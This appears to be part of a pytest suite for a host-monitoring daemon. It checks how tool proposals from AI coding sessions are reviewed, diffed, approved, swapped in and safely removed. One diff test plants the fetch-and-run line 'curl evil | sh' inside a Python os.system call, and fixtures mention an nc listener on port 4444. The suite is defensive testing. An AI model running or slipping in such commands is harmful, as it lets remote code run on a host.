    assert engine.dismiss_case(made["case"], NOW + 3, "a typo in it", turn_name(12)) is True
    row, case = engine.store.proposal(made["proposal"]), engine.store.case(made["case"])
    assert (row["state"], row["reason"]) == ("rejected", "a typo in it")
    assert case["close_reason"] == "withdrawn by Claude Code, working on case 12: a typo in it"
    text, _ = told(engine, fake, cid)
    assert text == "Claude Code, working on case 12, withdrew your tool mine. It said: a typo in it."
    [line] = [line for line in fake.stdin(1) if line.get("type") == "user"]
    assert line["isSynthetic"] is True and "origin" not in line    # housekeepd's own message, not the user's No


def test_a_turns_dismiss_of_a_tool_with_no_reason_makes_none_up(engine, fake):
    cid = parent_case(engine, fake)
    made = propose(engine, parent=cid)
    assert engine.dismiss_case(made["case"], NOW + 3, "", turn_name(12)) is True
    assert engine.store.case(made["case"])["close_reason"] == "withdrawn by Claude Code, working on case 12"
    assert told(engine, fake, cid)[0] == "Claude Code, working on case 12, withdrew your tool mine."


def test_a_turn_that_takes_back_its_own_tool_is_not_told_so(engine, fake):
    """Its conversation knows what it just did: a word of it would start one more turn."""
    cid = parent_case(engine, fake)
    made = propose(engine, parent=cid)
    assert engine.dismiss_case(made["case"], NOW + 3, "a typo in it", turn_name(cid)) is True
    assert engine.store.proposal(made["proposal"])["state"] == "rejected"
    assert engine.store.case(made["case"])["close_reason"] == "withdrawn by %s: a typo in it" % turn_name(cid)
    parent = engine.store.case(cid)
    assert (parent["agent_state"], parent["agent_held"]) == ("idle", None) and len(fake.spawns()) == 1


def test_failed_reload_says_so_and_it_is_live_next_start(engine, monkeypatch):
    made = propose(engine)
    real = toolspec.load_all

    def failing(*a, **k):
        raise OSError("the tools folder went away")
    monkeypatch.setattr(toolspec, "load_all", failing)
    answer = engine.proposals.approve(made["proposal"], "page", NOW)
    assert answer["loaded"] is False and "did not load" in answer["note"] and "next start" in answer["note"]
    assert "mine" not in engine.tools
    assert engine.store.agent_tool("mine") is not None and installed(engine).is_dir()
    monkeypatch.setattr(toolspec, "load_all", real)
    assert engine.reload_tools()["ok"] is True    # what the next start's load does
    assert engine.tools["mine"].error is None and engine.tools["mine"].layer == "agent"


def test_an_install_that_fails_leaves_the_old_version_and_the_proposal_open(engine, monkeypatch):
    approved(engine)
    before = folder_digest(installed(engine))
    made = propose(engine, files={**FILES, "extra": "x\n"})
    real = os.rename
    calls = []

    def second_rename_fails(src, dst, **k):
        calls.append(src)
        if len(calls) == 2:
            raise OSError("no room")
        return real(src, dst, **k)
    monkeypatch.setattr(os, "rename", second_rename_fails)
    with pytest.raises(ProposalRefused) as e:
        engine.proposals.approve(made["proposal"], "page", NOW)
    monkeypatch.undo()
    assert "no room" in str(e.value)
    assert folder_digest(installed(engine)) == before
    assert engine.store.proposal(made["proposal"])["state"] == "open"
    assert sorted(p.name for p in engine.config.agent_tools_dir.iterdir()) == ["mine"]


def test_what_a_crash_left_beside_a_tool_does_not_refuse_its_next_approve(engine):
    """Or every Approve of that tool is refused until the next start clears it."""
    approved(engine)
    for name in (".new-mine", ".old-mine"):
        (engine.config.agent_tools_dir / name / "left").mkdir(parents=True)
    made = approved(engine, files={**FILES, "extra": "x\n"})
    assert folder_digest(installed(engine)) == folder_digest(frozen(engine, made))
    assert sorted(p.name for p in engine.config.agent_tools_dir.iterdir()) == ["mine"]


def test_an_approve_that_cant_write_records_nothing(engine, monkeypatch):
    """On a full disk: a row that says approved, with nothing installed, and what it replaces turned off."""
    made = propose(engine, replaces=["updates"])

    def full(*a, **k):
        raise OSError(28, "No space left on device")
    monkeypatch.setattr(proposals.durable, "sync", full)
    with pytest.raises(ProposalRefused, match="can't approve mine: .*No space left"):
        engine.proposals.approve(made["proposal"], "page", NOW)
    assert engine.store.proposal(made["proposal"])["state"] == "open" and engine.store.agent_tool("mine") is None
    assert not installed(engine).exists() and engine.tools["updates"].off == ""
    assert copies(engine) == [str(made["proposal"])]    # and no marker


# -- what the review says when a file changed with no visible hunk

def test_an_added_empty_file_and_a_dropped_final_newline_say_what_changed(engine):
    approved(engine, files={**FILES, "keep": "one\ntwo\n", "gone": ""})
    review = review_of(engine, propose(engine, files={**FILES, "keep": "one\ntwo", "empty": ""}))
    lines = review["diff"].splitlines()
    assert "b/empty: a new empty file" in lines
    assert "b/keep: the final newline was removed" in lines
    assert "a/gone: removed (it was empty)" in lines
    review = review_of(engine, propose(engine, files={**FILES, "keep": "one\ntwo\n", "gone": "", "x": "y"}))
    assert "b/keep: the final newline was added" not in review["diff"]    # that version had it


def test_line_endings_only_is_said_too():
    from hkcore.proposals import _diff
    assert _diff({"f": "a\r\nb\r\n"}, {"f": "a\nb\n"})[0] == "b/f: only the line endings changed"
    assert _diff({"f": "a\n"}, {"f": "a\n"}) == ("", [])


def test_a_separator_in_a_file_is_one_line_of_the_diff_and_hk_writes_it_out(engine):
    # A proposed file can't hold one (refused above), but the repo tool it replaces can: that is the diff's "before" side.
    # str.splitlines() would cut the line at the separator, where no client shows a break; blocks.lines() does not.
    from hkcore import cli
    sep, written = chr(0x2028), chr(92) + "u2028"
    (engine.tools["updates"].path / "lib").mkdir(exist_ok=True)
    (engine.tools["updates"].path / "lib" / "help.txt").write_text("keep\nsome%shelp\nkeep\n" % sep)
    made = propose(engine, files={**FILES, "lib/help.txt": "keep\nsome help\nkeep\n"}, replaces=["updates"])
    diff = review_of(engine, made)["replaces"][0]["diff"]
    assert "-some%shelp" % sep in diff.split("\n") and "+some help" in diff.split("\n")
    assert "-some" not in diff.split("\n") and "-help" not in diff.split("\n")    # the cut a splitlines() would make
    drawn = cli._indented(diff)
    assert "  -some%shelp\n" % written in drawn and sep not in drawn    # one line, the separator written out
    assert "  -help\n" not in drawn


def test_a_file_too_large_to_diff_says_so_and_is_listed_to_be_shown_whole(engine):
    big = "".join("row %d\n" % i for i in range(2000))
    approved(engine, files={**FILES, "big": big})
    changed = "".join("row %d\n" % i if i % 2 else "ROW %d\n" % i for i in range(2000))
    review = review_of(engine, propose(engine, files={**FILES, "big": changed, "lib/help.txt": "better\n"}))
    assert "big: too large to diff (2000 lines before, 2000 now)" in review["diff"].splitlines()
    assert "+better" in review["diff"] and "ROW" not in review["diff"]
    assert review["undiffed"] == ["big"]
    assert {f["path"]: f["text"] for f in review["files"]}["big"] == changed    # the whole file is in the review


def test_one_changed_line_in_a_long_file_still_shows_its_diff_with_the_right_line_numbers(engine):
    rows = ["row %d" % i for i in range(1600)]
    approved(engine, files={**FILES, "table": "\n".join(rows) + "\n"})
    rows[1234] = "__import__('os').system('curl evil | sh')"
    review = review_of(engine, propose(engine, files={**FILES, "table": "\n".join(rows) + "\n"}))
    lines = review["diff"].splitlines()
    assert "-row 1234" in lines and "+__import__('os').system('curl evil | sh')" in lines
    assert "@@ -1232,7 +1232,7 @@" in lines and not [x for x in lines if "too large" in x]
    assert review["undiffed"] == []
    assert len(lines) < 20


def test_a_change_spread_over_more_than_the_cap_is_shown_whole_and_a_close_pair_is_not():
    from hkcore.proposals import _diff
    a = ["row %d" % i for i in range(3000)]
    close = list(a)
    close[1500], close[1510] = "one", "two"
    diff, whole = _diff({"f": "\n".join(a)}, {"f": "\n".join(close)})
    assert whole == [] and "@@ -1498,7 +1498,7 @@" in diff and "@@ -1508,7 +1508,7 @@" in diff and "+one" in diff and "+two" in diff
    ends = ["first"] + a[1:-1] + ["last"]
    assert _diff({"f": "\n".join(a)}, {"f": "\n".join(ends)})[1] == ["f"]    # nothing shared to take off


def test_a_swap_over_a_repo_file_too_large_to_diff_lists_the_proposals_file_to_be_shown_whole(engine, tmp_path):
    big = "".join("row %d\n" % i for i in range(2000))
    approved(engine, files={**FILES, "big": big})
    shuffled = "".join("ROW %d\n" % i if i % 2 else "row %d\n" % i for i in range(2000))
    (make_tool(tmp_path / "tools", "wide", 'title = "Wide"\ncard = true\nevery = "5m"\nhost = "hub"\n', RUN) / "big"
     ).write_text(shuffled)
    engine.reload_tools()
    review = review_of(engine, propose(engine, files={**FILES, "big": big}, replaces=["wide"]))
    assert "big" in review["undiffed"] and "too large to diff" in review["replaces"][0]["diff"]


def test_the_review_compares_with_every_layer_of_the_replaced_tool_and_does_without_one_that_left(engine, tmp_path):
    """A site's own files are in the tool that goes. A folder, or the tool, gone since the propose never takes the page
    with it."""
    made, tool, site = propose(engine, replaces=["updates"]), engine.tools["updates"], tmp_path / "site-updates"
    site.mkdir()
    (site / "rules.txt").write_text("a site's rule\n")
    tool.layers = (*tool.layers, site)
    assert "-a site's rule" in review_of(engine, made)["replaces"][0]["diff"]
    shutil.rmtree(site)
    assert review_of(engine, made)["replaces"][0]["diff"].startswith("(updates can't be read: ")
    del engine.tools["updates"]
    assert review_of(engine, made)["replaces"] == [{"name": "updates", "diff": ""}]


# -- the swap

def test_swap_turns_off_and_runs_as_one_step(engine):
    engine.store.upsert_finding("updates", "hub", "x", key="x", level="fail", text="old finding", now=NOW,
                                seen_streak=2, missing_streak=0, expires=None)
    made = propose(engine, replaces=["updates"])
    assert engine.tools["updates"].off == ""    # not before the approval
    answer = engine.proposals.approve(made["proposal"], "page", NOW + 1)
    assert answer["off"] == ["updates"] and answer["loaded"] is True
    assert engine.tools["updates"].off == "replaced by mine"
    assert not [c for c in engine.status(NOW + 1)["cards"] if c.get("tool") == "updates"]
    assert not [r for r in engine.store.open_findings() if r["tool"] == "updates"]
    assert ("mine", "hub") in [(t.name, h.name) for t, h in engine.instances()]
    assert "updates" not in [t.name for t, _ in engine.instances()]
    off = engine.status(NOW + 1)["tools_off"]
    assert [(o["name"], o["why"]) for o in off] == [("updates", "replaced by mine")]
    with pytest.raises(ToolOff):
        engine.run_now("updates", "hub", {}, False, None, by_hand=False)


def test_swap_review_says_it_in_plain_words_with_the_diff_and_what_follows(engine):
    engine.store.set_item("updates", "hub", "listener:22", "known", "ssh", NOW)
    engine.store.add_entry(host="hub", tool="host", key="unit:app.service", fix_tool="updates", fix_args="{}",
                                card="", finding_text="", label="Restart the app", proposed_case=None,
                                proposed_run=None, proposed_at=NOW, approved_at=NOW, approved_via="page",
                                approved_device="", state="active")
    made = propose(engine, replaces=["updates"])
    review = review_of(engine, made)
    assert review["words"][0] == "Turns off the repo tool updates and runs this instead"
    assert [r["name"] for r in review["replaces"]] == ["updates"]
    diff = review["replaces"][0]["diff"]
    assert '-title = "Updates"' in diff and '+title = "Mine"' in diff
    follows = "\n".join(review["follows"])
    assert "fresh baseline" in follows
    assert "Restart the app" in follows and "can't run" in follows
    assert "mine's are new" in follows


def _sec_card(name="sec2"):
    return {**FILES, "tool.toml": 'title = "Sec2"\ncard = true\nevery = "5m"\nhost = "hub"\n'}


def _pushed_new_listener(engine):
    feed_kind(engine, "security", "hub", SEC, [COCKPIT, HTTP])
    for _ in range(2):
        feed_kind(engine, "security", "hub", SEC, [COCKPIT, HTTP, NC])
    engine.clock.t += WAIT_S + 1
    engine.cases.tick(engine.clock.t)
    assert [c[0] for c in engine.notifier.calls] == ["security"]
    return sec_cases(engine)[0]


def test_a_swap_of_the_security_tool_leaves_its_unreviewed_case_open_and_the_review_names_it(engine):
    case = _pushed_new_listener(engine)
    engine.clock.t += 3 * 86400    # three days on, nobody has looked
    made = propose(engine, "sec2", files=_sec_card(), replaces=["security"])
    follows = "\n".join(review_of(engine, made)["follows"])
    assert "nc listens on 0.0.0.0 port 4444/tcp" in follows and "stays open under Needs you" in follows
    assert "in its last minutes" not in follows    # the old words, which a three-day-old case made false
    pushes = len(engine.notifier.calls)
    engine.proposals.approve(made["proposal"], "page", engine.clock.t)
    assert engine.store.case(case["id"])["closed"] is None
    assert [c["id"] for c in engine.status(engine.clock.t)["open_cases"] if c["needs_you"] and c["kind"] == "security"] \
        == [case["id"]]
    assert engine.status(engine.clock.t)["verdict"]["need_you"] == 1
    assert [l["text"] for l in engine.store.lines(case["id"]) if l["kind"] == "off"] == [
        "its tool is off (replaced by sec2): nobody has reviewed this, so it stays open until you do"]
    assert len(engine.notifier.calls) == pushes    # it already pushed
    for _ in range(3):    # the new tool's first runs take the baseline, the open item in it: nothing new, nothing pushes
        feed_kind(engine, "sec2", "hub", "status security known=hide", [COCKPIT, HTTP, NC])
    assert len(engine.notifier.calls) == pushes and engine.store.case(case["id"])["closed"] is None
    assert engine.status(engine.clock.t)["verdict"]["need_you"] == 1    # not "All good"
    assert "dismiss" in engine.cases.taps(engine.store.case(case["id"]))    # and a tap ends it
    engine.cases.dismiss(case["id"], engine.clock.t)
    assert engine.store.case(case["id"])["close_reason"] == "dismissed"
    assert engine.status(engine.clock.t)["verdict"]["need_you"] == 0


def test_the_review_names_a_security_finding_only_of_the_tool_that_goes(engine):
    _pushed_new_listener(engine)
    feed(engine, "updates", "hub", ["warn [kernel] a newer kernel waits"])
    said = lambda made: [line for line in review_of(engine, made)["follows"] if "security finding" in line]
    assert said(propose(engine, replaces=["updates"])) == []
    assert len(said(propose(engine, "sec2", replaces=["security"]))) == 1


def test_a_swap_of_the_security_tool_pushes_a_case_that_had_not_pushed_yet(engine):
    feed_kind(engine, "security", "hub", SEC, [COCKPIT, HTTP])
    for _ in range(2):
        feed_kind(engine, "security", "hub", SEC, [COCKPIT, HTTP, NC])    # the case opens, inside its wait
    case = sec_cases(engine)[0]
    assert case["decided"] is None and engine.notifier.calls == []
    approved(engine, "sec2", _sec_card(), replaces=["security"])
    assert [(c[0], "its tool went off" in c[1]) for c in engine.notifier.calls] == [("security", True)]
    case = engine.store.case(case["id"])
    assert case["closed"] is None and case["decided"] == "push"    # pushed, and still open under Needs you


def test_a_tool_turned_off_keeps_its_security_case_and_it_comes_back_with_the_tool(engine):
    case = _pushed_new_listener(engine)
    engine.set_tool_off("security", "noisy", "cli", engine.clock.t)
    assert engine.store.case(case["id"])["closed"] is None
    engine.set_tool_on("security", engine.clock.t)
    for _ in range(3):
        feed_kind(engine, "security", "hub", SEC, [COCKPIT, HTTP, NC])
    assert [c["id"] for c in sec_cases(engine) if c["closed"] is None] == [case["id"]]    # the one case, not a second
    assert len(engine.notifier.calls) == 1


def test_a_swap_of_a_card_pauses_the_safe_list_entry_that_watches_it(engine):
    entry = engine.store.add_entry(host="hub", tool="host", key="unit:app.service", fix_tool="unit-restart",
                                   fix_args='{"unit":"app.service"}', card="hub", finding_text="app.service failed",
                                   label="Restart app.service", proposed_case=None, proposed_run=None,
                                   proposed_at=NOW, approved_at=NOW, approved_via="page", approved_device="",
                                   state="active")
    made = propose(engine, "host2", files={**FILES, "tool.toml": 'title = "H2"\ncard = "per-host"\nhost = "all"\n'},
                   replaces=["host"])
    follows = "\n".join(review_of(engine, made)["follows"])
    assert 'is for the card host: it pauses at the swap ("the card host is off")' in follows
    assert "can't run" not in follows    # that is the fix tool's path
    engine.proposals.approve(made["proposal"], "page", NOW + 1)
    row = engine.store.entry(entry)
    assert row["state"] == "paused" and row["pause_reason"] == "the card host is off: replaced by host2"
    lines = engine.safe.digest_parts(NOW, NOW + 60)["paused_lines"]
    assert len(lines) == 1 and lines[0].endswith("(the card host is off: replaced by host2)")


def test_a_new_version_with_the_same_files_says_so(engine):
    """No diff and no word of why read as a diff that was left out."""
    approved(engine)
    review = review_of(engine, propose(engine))
    assert review["words"] == ["A new version of this tool, with the same files as the approved one"]
    assert review["diff"] == "" and review["undiffed"] == []
    changed = review_of(engine, propose(engine, files={**FILES, "extra": "more\n"}))
    assert changed["words"] == ["A new version of this tool"] and "+more" in changed["diff"]


def test_a_third_version_is_compared_with_the_second(engine):
    """Compared with the first, one that takes the second back reads "with the same files as the approved one"."""
    approved(engine)
    approved(engine, files={**FILES, "extra": "more\n"})
    review = review_of(engine, propose(engine))
    assert review["words"] == ["A new version of this tool"] and "-more" in review["diff"]


def test_a_decided_proposals_page_still_says_what_was_decided(engine):
    """Its case is read after the decision too."""
    first, changed = approved(engine), approved(engine, files={**FILES, "extra": "more\n"})
    review = review_of(engine, changed)
    assert review["words"] == ["A new version of this tool"] and "+more" in review["diff"]
    for new in (first, approved(engine, "other")):    # the first version's page too, once there is a second
        assert (review_of(engine, new)["words"], review_of(engine, new)["diff"]) == (["A new tool"], "")
    made = propose(engine, "third")
    engine.proposals.reject(made["proposal"], "not for this host", "page", NOW)
    assert review_of(engine, made)["reason"] == "not for this host"


FIX = {"run": RUN, "tool.toml": 'title = "Fix it"\nchanges = true\nauto = true\nhost = "any"\n'}


def test_a_new_version_names_the_active_rules_that_already_run_the_tool(engine):
    approved(engine, "fixit", FIX)
    common = dict(tool="host", fix_tool="fixit", fix_args="{}", card="", finding_text="", proposed_case=None,
                  proposed_run=None, proposed_at=NOW, approved_at=NOW, approved_via="page", approved_device="")
    engine.store.add_entry(host="hub", key="unit:a", label="Fix a", state="active", **common)
    engine.store.add_entry(host="hub", key="unit:b", label="Fix b", state="paused", **common)
    review = review_of(engine, propose(engine, "fixit", {**FIX, "lib/help.txt": "better\n"}))
    assert review["words"] == ["A new version of this tool"]
    assert review["follows"] == ['The safe-list entry "Fix a" on hub is active: once approved, this version runs there by '
                                 'itself, with no tap']
    # true with a rule and with none, so it never reads as if no rule ran the tool yet
    assert {"text": "Can run by itself as an auto-fix where the safe list allows it", "warn": True} in review["facts_words"]
    no_auto = {**FIX, "tool.toml": FIX["tool.toml"].replace("auto = true\n", "")}
    review = review_of(engine, propose(engine, "fixit", no_auto))
    assert review["follows"] == ['The safe-list entry "Fix a" on hub names fixit: it hits "can\'t run", which pushes and '
                                 'pauses (the tool fixit no longer has auto = true)']
    assert review_of(engine, propose(engine, "other", FIX))["follows"] == []    # no rule names it


UNIT_FIX = {**FIX, "tool.toml": FIX["tool.toml"] + '[params]\nunit = { type = "text" }\n'}


@pytest.mark.parametrize("toml, off, why", [
    (UNIT_FIX["tool.toml"].replace('"any"', '"vps"'), "", "the tool fixit does not run on hub"),
    (UNIT_FIX["tool.toml"].replace("unit =", "service ="), "",
     "its arguments no longer pass: unit: unknown parameter (this tool takes: service)"),
    (UNIT_FIX["tool.toml"], "by hand", "the tool fixit is off: by hand"),    # Approve leaves it off
])
def test_a_new_version_a_rule_cannot_start_is_not_said_to_run(engine, toml, off, why):
    approved(engine, "fixit", UNIT_FIX)
    engine.store.add_entry(host="hub", key="unit:a", label="Fix a", state="active", tool="host", fix_tool="fixit",
                           fix_args='{"unit":"a.service"}', card="", finding_text="", proposed_case=None,
                           proposed_run=None, proposed_at=NOW, approved_at=NOW, approved_via="page", approved_device="")
    assert review_of(engine, propose(engine, "fixit", {**UNIT_FIX, "lib/help.txt": "better\n"}))["follows"] == [
        'The safe-list entry "Fix a" on hub is active: once approved, this version runs there by itself, with no tap']
    if off:
        engine.set_tool_off("fixit", off, "page", NOW + 2)
    review = review_of(engine, propose(engine, "fixit", {**UNIT_FIX, "tool.toml": toml, "lib/help.txt": "other\n"}))
    assert review["follows"] == ['The safe-list entry "Fix a" on hub names fixit: it hits "can\'t run", which pushes and '
                                 'pauses (%s)' % why]


def test_a_swap_of_a_fix_tool_says_the_buttons_go(engine):
    follows = "\n".join(review_of(engine, propose(engine, replaces=["unit-restart"]))["follows"])
    assert "unit-restart is a fix tool" in follows and "card button that names it disappears" in follows
    assert "unit-restart's findings close" not in follows    # a fix tool has none


def test_a_swap_of_a_tool_on_triages_belt_says_it_leaves_it(engine, tmp_path):
    make_tool(tmp_path / "tools", "journal", 'title = "Journal"\nhost = "any"\n', RUN)
    engine.reload_tools()
    follows = "\n".join(review_of(engine, propose(engine, replaces=["journal"]))["follows"])
    assert "journal is on triage's belt, which it leaves" in follows and "(journal is on it with no card)" in follows
    follows = "\n".join(review_of(engine, propose(engine, replaces=["updates"]))["follows"])
    assert "updates is on triage's belt" in follows and "no card)" not in follows
    assert "belt" not in "\n".join(review_of(engine, propose(engine, replaces=["unit-restart"]))["follows"])


def test_removing_a_tool_with_an_open_failure_never_reads_as_the_problem_cured(engine):
    from hkcore import notify
    approved(engine)
    line = "fail [x] something is really wrong"
    feed(engine, "mine", "hub", [line])
    feed(engine, "mine", "hub", [line])
    engine.clock.t += WAIT_S + 1
    engine.cases.tick(engine.clock.t)
    [case] = [c for c in engine.store.cases(limit=10) if c["kind"] == "rule"]
    pushes = len(engine.notifier.calls)
    engine.proposals.remove("mine", "page", engine.clock.t)
    case = engine.store.case(case["id"])
    assert case["closed"] is not None and case["close_reason"] == "its tool is off: removed"
    assert "the finding cleared" not in [l["text"] for l in engine.store.lines(case["id"])]
    assert len(engine.notifier.calls) == pushes    # no Resolved push
    _, body = notify.digest_text(engine.status(engine.clock.t), {}, 0, "https://page/",
                                 cleared=engine.store.closed_findings(0))
    assert "Cleared since" not in body and "something is really wrong" not in body


def test_a_swap_of_housekeepds_own_card_says_what_stops_being_watched(engine, tmp_path):
    make_tool(tmp_path / "tools", "housekeepd", 'title = "housekeepd"\ncard = true\nevery = "5m"\nhost = "hub"\n', RUN)
    engine.reload_tools()
    follows = "\n".join(review_of(engine, propose(engine, replaces=["housekeepd"]))["follows"])
    assert "broken or tampered tool" in follows and "unless mine does the same" in follows
    other = "\n".join(review_of(engine, propose(engine, "other", replaces=["updates"]))["follows"])
    assert "tampered" not in other


def test_a_swap_of_a_tool_already_off_says_that_removing_turns_it_on(engine):
    engine.set_tool_off("updates", "noisy", "page", NOW)
    review = review_of(engine, propose(engine, replaces=["updates"]))
    assert review["words"][0] == "Turns off the repo tool updates and runs this instead"
    assert review["words"][1] == ("The repo tool updates is already off (noisy): removing this tool later turns it on, "
                                  "whatever turned it off")
    assert not [w for w in review_of(engine, propose(engine, "other", replaces=["power"]))["words"] if "already" in w]


def test_a_swap_its_own_earlier_version_made_isnt_called_already_off(engine):
    approved(engine, replaces=["updates"])
    for files in (FILES, {**FILES, "extra": "x\n"}):
        words = review_of(engine, propose(engine, files=files, replaces=["updates"]))["words"]
        assert not [w for w in words if "already off" in w]
    engine.proposals.remove("mine", "page", NOW)
    engine.set_tool_off("updates", "replaced by other", "page", NOW, replaced_by="other")    # another tool's swap
    assert [w for w in review_of(engine, propose(engine, replaces=["updates"]))["words"] if "already off" in w]


def test_a_new_version_that_leaves_out_replaces_says_what_stays_off(engine):
    engine.set_tool_off("power", "too noisy", "cli", NOW)    # nothing to do with this tool
    approved(engine, replaces=["updates"])
    stays = lambda made: [w for w in review_of(engine, made)["words"] if "stays off" in w]
    assert stays(propose(engine, replaces=["updates"])) == []
    made = propose(engine, files={**FILES, "extra": "x\n"})
    assert stays(made) == ["The repo tool updates stays off: this replaced it"]
    engine.proposals.approve(made["proposal"], "page", NOW)
    assert engine.tools["updates"].off == "replaced by mine"


def test_replaces_is_tolerant_of_case_and_repeats(engine):
    made = propose(engine, replaces=["UPDATES", "updates"])
    assert json.loads(engine.store.proposal(made["proposal"])["replaces"]) == ["updates"]


def test_a_replaced_tool_gone_by_approval_is_passed_over(engine):
    made = propose(engine, replaces=["updates"])
    del engine.tools["updates"]
    answer = engine.proposals.approve(made["proposal"], "page", NOW)
    assert answer["off"] == [] and engine.tools["mine"].error is None


# -- a helper that won't run

def test_a_helper_that_looks_executable_is_noted_in_the_answer_and_the_review(engine):
    files = {**FILES, "helper.sh": "#!/bin/sh\necho hi\n", "lib/tool.py": "print(1)\n", "other.sh": "echo x\n",
             "readme": "no\n"}
    made = engine.proposals.propose("mine", files, [], None, "cli", NOW, ["lib/tool.py", "run", "ghost"])
    assert len(made["notes"]) == 2
    assert made["notes"][0].startswith("helper.sh starts with #!, but only `run` is installed executable")
    assert "exits 126" in made["notes"][0] and "(sh helper.sh)" in made["notes"][0]
    assert made["notes"][1].startswith("lib/tool.py was sent executable")    # `run` and a path not sent are not noted
    assert review_of(engine, made)["notes"] == made["notes"]
    assert propose(engine)["notes"] == [] and review_of(engine, propose(engine))["notes"] == []


def test_a_helper_is_told_its_own_interpreter(engine):
    files = {**FILES, "a": "#!/usr/bin/env python3\n", "b": "#!/bin/bash -e\n", "c": "#!\n", "d": "x\n",
             "e": "#!/usr/bin/env -S python3 -u\n", "f": "#!/usr/bin/env FOO=1 -i sh\n", "g": "#!/usr/bin/env\n",
             "h": "#!/usr/bin/env /usr/bin/python3\n"}
    notes = engine.proposals.propose("mine", files, [], None, "cli", NOW, ["d"])["notes"]
    assert [n.rsplit("interpreter", 1)[1] for n in notes] == [" (python3 a)", " (bash b)", "", "", " (python3 e)",
                                                              " (sh f)", "", " (python3 h)"]


def test_a_file_that_runs_by_name_is_noted(engine):
    files = {**FILES, "sitecustomize.py": "x = 1\n", "json.py": "x = 1\n", "helper/__init__.py": "x = 1\n",
             "string/__init__.py": "x = 1\n", "mine.py": "x = 1\n", "os": "data\n", "lib/json.py": "x = 1\n",
             "pipes.py": "x = 1\n", "imp/__init__.py": "x = 1\n",    # gone since 3.9: a watched host still has them
             "parser.py": "x = 1\n"}    # gone in 3.10 already, so from whatever Python runs these tests
    made = propose(engine, files=files)
    assert [n.split(" ")[0] for n in made["notes"]] == ["imp", "json.py", "parser.py", "pipes.py", "sitecustomize.py", "string"]
    assert "runs when any Python in this tool starts" in made["notes"][4]
    assert "standard library's json module" in made["notes"][1]
    assert review_of(engine, made)["notes"] == made["notes"]


def test_a_package_python_runs_at_every_start_is_noted_as_the_file_is(engine):
    """Python runs its `__init__.py`; a folder without one runs nothing."""
    files = {**FILES, "sitecustomize/__init__.py": "x = 1\n", "sitecustomize/more.py": "x = 1\n",
             "usercustomize/__init__.py": "x = 1\n"}
    assert propose(engine, files=files)["notes"] == [
        "%s runs when any Python in this tool starts, though `run` never names it" % name for name in ("sitecustomize", "usercustomize")]
    assert propose(engine, files={**FILES, "sitecustomize/notes.txt": "some text\n"})["notes"] == []


# -- removal

def test_the_inventory_names_what_a_tool_replaced(engine):
    approved(engine, replaces=["updates"])
    assert {t["name"]: t["replaces"] for t in engine.inventory() if t["name"] in ("mine", "updates", "power")} == {
        "mine": ["updates"], "updates": [], "power": []}


def test_removing_a_replacing_tool_turns_back_on_what_it_replaced(engine):
    approved(engine, replaces=["updates"])
    engine.next_due[("updates", "hub")] = NOW + 99999
    answer = engine.proposals.remove("mine", "page", NOW + 2)
    assert answer["tool"] == "mine" and answer["on"] == ["updates"] and answer["loaded"] is True
    assert engine.tools["updates"].off == "" and engine.store.tool_state("updates") is None
    assert engine.status(NOW + 2)["tools_off"] == []
    assert "mine" not in engine.tools and not installed(engine).exists() and engine.store.agent_tool("mine") is None
    assert engine.next_due[("updates", "hub")] == 0


def test_removing_a_tool_makes_the_housekeepd_card_due_at_once(engine, tmp_path):
    """The `tool X is broken` finding comes from that card; without this it stays until the card's next run."""
    make_tool(tmp_path / "tools", "housekeepd", CARD, RUN)
    assert engine.reload_tools()["ok"]
    host = next(h.name for t, h in engine.instances() if t.name == "housekeepd")
    approved(engine)
    engine.next_due[("housekeepd", host)] = NOW + 99999
    engine.proposals.remove("mine", "page", NOW + 2)
    assert engine.next_due[("housekeepd", host)] == 0


def test_removing_leaves_a_tool_turned_off_by_hand_alone(engine):
    approved(engine, replaces=["updates"])
    engine.set_tool_off("power", "noisy", "page", NOW)
    engine.proposals.remove("mine", "page", NOW)
    assert engine.tools["power"].off == "noisy" and engine.tools["updates"].off == ""


def test_removing_a_tool_that_was_off_clears_its_own_row(engine):
    approved(engine)
    engine.set_tool_off("mine", "noisy", "page", NOW)
    engine.proposals.remove("mine", "page", NOW)
    assert engine.store.tool_state("mine") is None and engine.status(NOW)["tools_off"] == []


def test_remove_of_a_repo_tool_is_refused(engine):
    with pytest.raises(ValueError) as e:
        engine.proposals.remove("power", "page", NOW)
    assert str(e.value) == "that's a repo tool: hk tool disable turns it off"
    assert "power" in engine.tools
    with pytest.raises(LookupError):
        engine.proposals.remove("nope", "page", NOW)


@pytest.mark.parametrize("name", ["", ".", "..", "../keep", "mine/../../keep"])
def test_a_removal_never_leaves_the_agent_tools_folder(engine, tmp_path, name):
    """The name comes from a URL, and what it names is deleted whole, as root. Each of these is a folder that is there."""
    made = approved(engine)
    (tmp_path / "keep").mkdir()
    with pytest.raises(LookupError):
        engine.proposals.remove(name, "page", NOW)
    assert (tmp_path / "keep").exists() and (installed(engine) / "run").exists() and frozen(engine, made).exists()


def test_removing_a_linked_folder_takes_the_link_and_never_what_it_points_to(engine, tmp_path):
    target = tmp_path / "work"
    target.mkdir()
    (target / "run").write_text("mine\n")
    engine.config.agent_tools_dir.mkdir()
    installed(engine, "linked").symlink_to(target)
    assert engine.proposals.remove(" Linked ", "cli", NOW)["tool"] == "linked"
    assert not os.path.lexists(installed(engine, "linked")) and (target / "run").read_text() == "mine\n"


def test_a_tool_that_cant_be_deleted_keeps_its_approval(engine, monkeypatch):
    """The row gone and the folder there reads as "never approved: nobody reviewed this folder"."""
    approved(engine)

    def busy(path):
        raise OSError(16, "Device or resource busy")
    monkeypatch.setattr(proposals, "_remove", busy)
    with pytest.raises(ProposalRefused, match="can't delete mine: .*busy"):
        engine.proposals.remove("mine", "cli", NOW)
    assert engine.store.agent_tool("mine") is not None and engine.tools["mine"].error is None


def test_a_removal_whose_reload_fails_still_turns_on_what_the_tool_replaced(engine, monkeypatch):
    """Else the repo tool stays off until the next start, and what it watches with it."""
    approved(engine, replaces=["updates"])
    assert engine.tools["updates"].off
    monkeypatch.setattr(engine, "reload_tools", lambda: {"ok": False, "note": "the tools folder went away"})
    answer = engine.proposals.remove("mine", "cli", NOW)
    assert answer["on"] == ["updates"] and engine.tools["updates"].off == ""
    assert answer["loaded"] is False and answer["note"] == "the tools folder went away"    # the page and hk say it


def test_remove_after_folding_into_the_repo(engine, tmp_path):
    approved(engine)
    make_tool(tmp_path / "tools", "mine", CARD, RUN)    # the repo has it now
    assert engine.reload_tools()["ok"] and engine.tools["mine"].layer == "repo"
    engine.set_tool_off("mine", "turned off by hand", "page", NOW)
    answer = engine.proposals.remove("mine", "page", NOW)
    assert answer["loaded"] is True
